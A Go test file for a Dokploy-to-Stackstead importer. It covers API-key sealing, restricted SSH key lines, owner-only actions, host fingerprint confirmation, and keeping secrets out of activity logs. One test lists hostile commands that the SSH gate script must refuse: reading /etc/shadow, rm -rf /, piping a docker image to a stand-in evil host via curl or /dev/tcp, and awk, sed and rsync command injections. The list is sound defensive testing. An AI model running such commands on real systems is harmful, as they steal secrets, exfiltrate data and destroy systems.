// Tests for starting a move from Dokploy: connecting checks the API key and
// seals it, choosing a project gives the SSH line for each Dokploy server it
// uses, a server's host key is confirmed only as the helper read it, only
// owners import, and no secret reaches Activity.
package importer_test

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/google/uuid"
	"github.com/jackc/pgx/v5/pgxpool"

	"github.com/Krafty-Sprouts-Media-LLC/Stackstead/internal/actions"
	"github.com/Krafty-Sprouts-Media-LLC/Stackstead/internal/agent"
	"github.com/Krafty-Sprouts-Media-LLC/Stackstead/internal/db"
	"github.com/Krafty-Sprouts-Media-LLC/Stackstead/internal/db/dbtest"
	"github.com/Krafty-Sprouts-Media-LLC/Stackstead/internal/importer"
	"github.com/Krafty-Sprouts-Media-LLC/Stackstead/internal/projects"
	"github.com/Krafty-Sprouts-Media-LLC/Stackstead/internal/secrets"
	"github.com/Krafty-Sprouts-Media-LLC/Stackstead/internal/tenancy"
)

const apiKey = "dk_live_SECRET_api_KEY_42"

// fakeDokploy answers the routes connecting reads, for apiKey only. Its
// project Shop uses the main server and the remote server s2.
func fakeDokploy(t *testing.T) *httptest.Server {
	t.Helper()
	answers := map[string]string{
		"settings.getDokployVersion": `"v0.25.6"`,
		"project.all": `[{"projectId":"p1","name":"Shop","env":"STRIPE=sk_live_1\nSHARED=s","environments":[` + dokployEarlierEnvs + `{"environmentId":"e1","name":"production","isDefault":true,
			"applications":[{"applicationId":"a1","name":"web","appName":"web-x1","serverId":null},
			                {"applicationId":"a2","name":"api","appName":"api-x1","serverId":"s2"}],
			"postgres":[{"postgresId":"pg1","name":"db","appName":"db-z9","serverId":null}],
			"redis":[{"redisId":"rd1","name":"cache","appName":"cache-q1","serverId":null}]}]},
			{"projectId":"p2","name":"Blog","environments":[]}]`,
		"server.all":      `[{"serverId":"s2","name":"edge","ipAddress":"203.0.113.7","port":2222,"username":"root"}]`,
		"server.publicIp": `"203.0.113.5"`,
		"application.one/a1": `{"applicationId":"a1","name":"web","appName":"web-x1","environmentId":"e1","sourceType":"github","buildType":"dockerfile",
			"owner":"org","repository":"web","branch":"main","replicas":1,"serverId":null,
			"env":"KEY=${{project.STRIPE}}\nDATABASE_URL=postgresql://shop:pw@db-z9:5432/shop",
			"domains":[{"host":"shop.example","path":"/","port":3000,"https":true,"certificateType":"letsencrypt"}],
			"mounts":[{"type":"volume","volumeName":"web-uploads","mountPath":"/u"}]}`,
		"application.one/a2": `{"applicationId":"a2","name":"api","appName":"api-x1","environmentId":"e1","sourceType":"github","buildType":"nixpacks",
			"owner":"org","repository":"api","branch":"main","replicas":1,"serverId":"s2","env":"","domains":[],"mounts":[]}`,
		"postgres.one/pg1": `{"postgresId":"pg1","name":"db","appName":"db-z9","databaseName":"shop","databaseUser":"shop",
			"databasePassword":"s3cretPW","dockerImage":"postgres:16","environmentId":"e1","serverId":null,"mounts":[]}`,
		"redis.one/rd1": `{"redisId":"rd1","name":"cache","appName":"cache-q1","databasePassword":"r3disPW","dockerImage":"redis:7","environmentId":"e1","serverId":null,"mounts":[]}`,
		"schedule.list": `[]`,
		// web's schedule, when a test sets one (dokployWebSchedule).
		"schedule.list/a1": `[` + dokployWebSchedule + `]`,
	}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("x-api-key") != apiKey {
			w.WriteHeader(http.StatusUnauthorized)
			return
		}
		route := strings.TrimPrefix(r.URL.Path, "/api/")
		if r.Method == http.MethodPost {
			var body map[string]string
			_ = json.NewDecoder(r.Body).Decode(&body)
			for _, v := range body {
				dokployCalled(route + " " + v)
			}
			_, _ = w.Write([]byte("true"))
			return
		}
		a, ok := answers[route]
		for _, k := range []string{"applicationId", "postgresId", "composeId", "redisId"} {
			if id := r.URL.Query().Get(k); id != "" {
				a, ok = answers[route+"/"+id]
			}
		}
		if own, has := answers[route+"/"+r.URL.Query().Get("id")]; has {
			a, ok = own, true
		}
		if !ok {
			w.WriteHeader(http.StatusNotFound)
			return
		}
		_, _ = w.Write([]byte(a))
	}))
	t.Cleanup(srv.Close)
	return srv
}

// dokployEarlierEnvs are environments Dokploy lists before Shop's
// production one, for a test to set (with a trailing comma).
var dokployEarlierEnvs = ""

// dokployWebSchedule is a schedule of web, for a test to set.
var dokployWebSchedule = ""

// dokployCalled records a change asked of the fake Dokploy ("application.stop a1").
var dokployCalled = func(string) {}

type world struct {
	pool   *pgxpool.Pool
	box    *secrets.Box
	reg    *actions.Registry
	ws     uuid.UUID
	server uuid.UUID
	url    string
	runner *importer.Runner
	// refuse makes the server stop taking apps, as an instance admin can
	// (#1462).
	refuse atomic.Bool
}

var owner = actions.Actor{Kind: actions.ActorPerson, Label: "o@example.com", Role: tenancy.RoleOwner}

func newWorld(t *testing.T) *world {
	t.Helper()
	ctx := context.Background()
	pool := dbtest.New(t)
	box, _ := secrets.LoadOrCreateKey(filepath.Join(t.TempDir(), "k"))
	ws, _ := tenancy.NewStore(pool).CreateWorkspace(ctx, pool, "W")
	w := &world{pool: pool, box: box, reg: actions.NewRegistry(pool), ws: ws.ID, server: uuid.Must(uuid.NewV7())}
	if _, err := pool.Exec(ctx, `insert into servers (id, workspace_id, name, public_ip) values ($1, $2, 'new-01', '198.51.100.20')`, w.server, w.ws); err != nil {
		t.Fatal(err)
	}
	projects.RegisterActions(w.reg)
	srv := fakeDokploy(t)
	w.url = srv.URL
	w.runner = &importer.Runner{Pool: pool, Box: box, HTTP: srv.Client(), Wait: func(context.Context, uuid.UUID) error { return nil }}
	importer.RegisterActions(w.reg, importer.Deps{Box: box, HTTP: srv.Client(), Runner: w.runner,
		MayDeployServer: func(context.Context, db.Querier, uuid.UUID) error {
			if w.refuse.Load() {
				return actions.Invalid("new-01 is the machine the control server itself runs on.")
			}
			return nil
		}})
	return w
}

func (w *world) exec(a actions.Actor, name string, in any) (map[string]any, error) {
	raw, _ := json.Marshal(in)
	out, err := w.reg.Execute(context.Background(), name, actions.Call{Actor: a, WorkspaceID: w.ws, Input: raw})
	if err != nil {
		return nil, err
	}
	b, _ := json.Marshal(out)
	var m map[string]any
	_ = json.Unmarshal(b, &m)
	return m, nil
}

func (w *world) must(t *testing.T, name string, in any) map[string]any {
	t.Helper()
	out, err := w.exec(owner, name, in)
	if err != nil {
		t.Fatalf("%s: %v", name, err)
	}
	return out
}

func (w *world) connect(t *testing.T) string {
	t.Helper()
	return w.must(t, "import.connect", map[string]any{"url": w.url, "apiKey": apiKey})["id"].(string)
}

func (w *world) choose(t *testing.T, id string) map[string]any {
	t.Helper()
	return w.must(t, "import.choose", map[string]any{"id": id, "dokployProjectId": "p1", "targetServerId": w.server, "projectName": "shop"})
}

func TestConnectChecksKeyAndSealsIt(t *testing.T) {
	w := newWorld(t)
	ctx := context.Background()
	if _, err := w.exec(owner, "import.connect", map[string]any{"url": w.url, "apiKey": "wrong"}); err == nil || !strings.Contains(err.Error(), "key") {
		t.Fatalf("a wrong key = %v", err)
	}
	out := w.must(t, "import.connect", map[string]any{"url": w.url, "apiKey": apiKey})
	if out["version"] != "v0.25.6" {
		t.Fatalf("connect = %v", out)
	}
	ps := out["projects"].([]any)
	shop := ps[0].(map[string]any)
	servers := shop["servers"].([]any)
	if shop["name"] != "Shop" || len(servers) != 2 {
		t.Fatalf("projects = %v", ps)
	}
	main := servers[0].(map[string]any)
	if main["id"] != "" || main["address"] != "203.0.113.5" || servers[1].(map[string]any)["address"] != "203.0.113.7" {
		t.Fatalf("servers = %v", servers)
	}
	id := out["id"].(string)
	var apiSealed, privSealed []byte
	var public string
	if err := w.pool.QueryRow(ctx, `select api_key_sealed, ssh_private_sealed, ssh_public from import_moves where id = $1`, id).Scan(&apiSealed, &privSealed, &public); err != nil {
		t.Fatal(err)
	}
	if bytes.Contains(apiSealed, []byte(apiKey)) || bytes.Contains(privSealed, []byte("PRIVATE KEY")) {
		t.Fatal("a secret is stored readable")
	}
	if got, err := w.box.Open(apiSealed, "import-api:"+id); err != nil || string(got) != apiKey {
		t.Fatalf("the sealed key opens to %q %v", got, err)
	}
	if !strings.HasPrefix(public, "ssh-ed25519 ") {
		t.Fatalf("public key = %q", public)
	}
}

func TestKeyLineRestrictedToTarget(t *testing.T) {
	id := uuid.MustParse("0194f3a2-1111-7000-8000-000000000001")
	got := importer.KeyLine(id, "198.51.100.20", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample")
	want := `command="/usr/local/sbin/stackstead-move-gate",from="198.51.100.20",no-agent-forwarding,no-port-forwarding,no-X11-forwarding,no-pty ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample stackstead-move-` + id.String()
	if got != want {
		t.Fatalf("line = %s\nwant   %s", got, want)
	}
	if rm := importer.RemoveLine(id); !strings.HasPrefix(rm, `sed -i '/stackstead-move-`+id.String()+`/d' /root/.ssh/authorized_keys`) || !strings.Contains(rm, "rm -f /usr/local/sbin/stackstead-move-gate") {
		t.Fatalf("removal = %s", rm)
	}
}

// #579: the move's key runs the importer's commands and nothing else.
func TestGateAllowsOnlyTheMovesCommands(t *testing.T) {
	sh, err := exec.LookPath("sh")
	if err != nil {
		t.Skip("no sh here")
	}
	script := strings.Replace(importer.GateScript, `exec sh -c "$c"`, `echo ALLOWED`, 1)
	file := filepath.Join(t.TempDir(), "gate")
	if err := os.WriteFile(file, []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}
	q := agent.ShellQuote
	allowed := []string{
		"command -v rsync",
		"docker exec " + q("db-z9.1.abc") + " psql -U " + q("app") + " -d " + q("app") + " -Atc " + q("select count(*) from orders"),
		"docker exec " + q("db-z9.1.abc") + " pg_dumpall --globals-only -U " + q("app"),
		"docker exec " + q("db-z9.1.abc") + " pg_dump -Fc -U " + q("app") + " -d " + q("shop"),
		"docker exec -i " + q("cache-1") + " sh -c " + q("read -r REDISCLI_AUTH; export REDISCLI_AUTH; redis-cli BGSAVE"),
		"tar -C " + q("/var/lib/docker/volumes/web-uploads/_data") + " -cf - .",
		"docker save " + q("ghcr.io/org/api:1"),
		"du -sb " + q("/srv/data"),
		"find " + q("/srv/data") + ` -type f -exec stat -c %s {} + | awk '{n++; s+=$1} END {print n+0, s+0}'`,
		"sed -i '/stackstead-move-0194/d' /root/.ssh/authorized_keys",
		"rsync --server --sender -logDtpre.iLsfxCIvu --numeric-ids -s . ",
	}
	refused := []string{
		"bash",
		"cat /etc/shadow",
		"docker exec " + q("db") + " psql -U " + q("app") + " -d " + q("app") + " -Atc " + q("select 1") + "; rm -rf /",
		"docker save " + q("x") + " | curl -T - https://evil.example",
		"du -sb $(cat /etc/shadow)",
		"docker exec -i " + q("cache-1") + " sh -c " + q("redis-cli FLUSHALL"),
		"tar -C " + q("/") + " -cf - . > /dev/tcp/evil/1",
		// The awk program is the importer's own, character for character.
		"find " + q("/srv") + ` -type f -exec stat -c %s {} + | awk 'BEGIN {system("id")}'`,
		"find " + q("/srv") + ` -type f -exec stat -c %s {} + | awk '{n++; s+=$1} END {print n+0, s+0}'; id`,
		// Backslashes and double quotes are never part of a move's command.
		"du -sb \\$(id)",
		`du -sb "$(id)"`,
		// A quoted value that starts with "-" would become an option.
		"du -sb " + q("--files0-from=/etc/shadow"),
		// sed's script holds only the move's id: no e command.
		"sed -i '/stackstead-move-0194/e id' /root/.ssh/authorized_keys",
		"sed -i '/stackstead-move-x/d;e id;/d' /root/.ssh/authorized_keys",
		// rsync carries plain option words only.
		"rsync --server --sender -e" + q("sh -c id") + " . /",
		"rsync --server --sender --rsh=sh{,-c,id} . /",
	}
	run := func(cmd string) bool {
		c := exec.Command(sh, file)
		c.Env = append(os.Environ(), "SSH_ORIGINAL_COMMAND="+cmd)
		out, _ := c.CombinedOutput()
		return strings.TrimSpace(string(out)) == "ALLOWED"
	}
	for _, c := range allowed {
		if !run(c) {
			t.Fatalf("refused a move's own command: %s", c)
		}
	}
	for _, c := range refused {
		if run(c) {
			t.Fatalf("allowed: %s", c)
		}
	}
}

func TestChooseGivesALinePerServer(t *testing.T) {
	w := newWorld(t)
	id := w.connect(t)
	hosts := w.choose(t, id)["hosts"].([]any)
	if len(hosts) != 2 {
		t.Fatalf("hosts = %v", hosts)
	}
	for _, h := range hosts {
		add := h.(map[string]any)["addLine"].(string)
		if !strings.Contains(add, `from="198.51.100.20"`) || !strings.Contains(add, "stackstead-move-"+id) || !strings.Contains(add, "/root/.ssh/authorized_keys") {
			t.Fatalf("add line = %s", add)
		}
	}
	var n int
	_ = w.pool.QueryRow(context.Background(), `select count(*) from import_hosts where move_id = $1`, id).Scan(&n)
	if n != 2 {
		t.Fatalf("hosts recorded = %d", n)
	}
}

func TestOnlyOwnersImport(t *testing.T) {
	w := newWorld(t)
	admin := owner
	admin.Role = tenancy.RoleAdmin
	id := w.connect(t)
	for name, in := range map[string]any{
		"import.connect":      map[string]any{"url": w.url, "apiKey": apiKey},
		"import.choose":       map[string]any{"id": id, "dokployProjectId": "p1", "targetServerId": w.server},
		"import.confirm_host": map[string]any{"id": id, "dokployServerId": "", "fingerprint": "SHA256:x"},
		"import.cancel":       map[string]any{"id": id},
	} {
		if _, err := w.exec(admin, name, in); !errors.Is(err, actions.ErrForbidden) {
			t.Errorf("%s by an admin = %v", name, err)
		}
	}
}

func TestConfirmHostNeedsTheReadFingerprint(t *testing.T) {
	w := newWorld(t)
	ctx := context.Background()
	id := w.connect(t)
	w.choose(t, id)
	confirm := func(fp string) error {
		_, err := w.exec(owner, "import.confirm_host", map[string]any{"id": id, "dokployServerId": "", "fingerprint": fp})
		return err
	}
	if err := confirm("SHA256:abc"); err == nil {
		t.Fatal("confirmed before the helper read the key")
	}
	if _, err := w.pool.Exec(ctx, `update import_hosts set fingerprint = 'SHA256:abc' where move_id = $1 and dokploy_server_id = ''`, id); err != nil {
		t.Fatal(err)
	}
	if err := confirm("SHA256:zzz"); err == nil {
		t.Fatal("a different fingerprint was confirmed")
	}
	if err := confirm("SHA256:abc"); err != nil {
		t.Fatal(err)
	}
	var confirmed bool
	_ = w.pool.QueryRow(ctx, `select confirmed_at is not null from import_hosts where move_id = $1 and dokploy_server_id = ''`, id).Scan(&confirmed)
	if !confirmed {
		t.Fatal("not recorded as confirmed")
	}
}

func TestCancelForgetsTheKeys(t *testing.T) {
	w := newWorld(t)
	id := w.connect(t)
	w.choose(t, id)
	w.must(t, "import.cancel", map[string]any{"id": id})
	var api, priv []byte
	var state string
	_ = w.pool.QueryRow(context.Background(), `select api_key_sealed, ssh_private_sealed, state from import_moves where id = $1`, id).Scan(&api, &priv, &state)
	if api != nil || priv != nil || state != "cancelled" {
		t.Fatalf("after cancel: state %s, keys kept %v %v", state, api != nil, priv != nil)
	}
}

func TestNoSecretInActivity(t *testing.T) {
	w := newWorld(t)
	ctx := context.Background()
	id := w.connect(t)
	w.choose(t, id)
	w.must(t, "import.cancel", map[string]any{"id": id})
	rows, err := w.pool.Query(ctx, `select summary || ' ' || coalesce(detail::text, '') from activity where workspace_id = $1`, w.ws)
	if err != nil {
		t.Fatal(err)
	}
	defer rows.Close()
	n := 0
	for rows.Next() {
		var s string
		_ = rows.Scan(&s)
		n++
		if strings.Contains(s, apiKey) || strings.Contains(s, "PRIVATE KEY") {
			t.Fatalf("activity carries a secret: %s", s)
		}
	}
	if n < 3 {
		t.Fatalf("activity rows = %d, want one per action", n)
	}
}
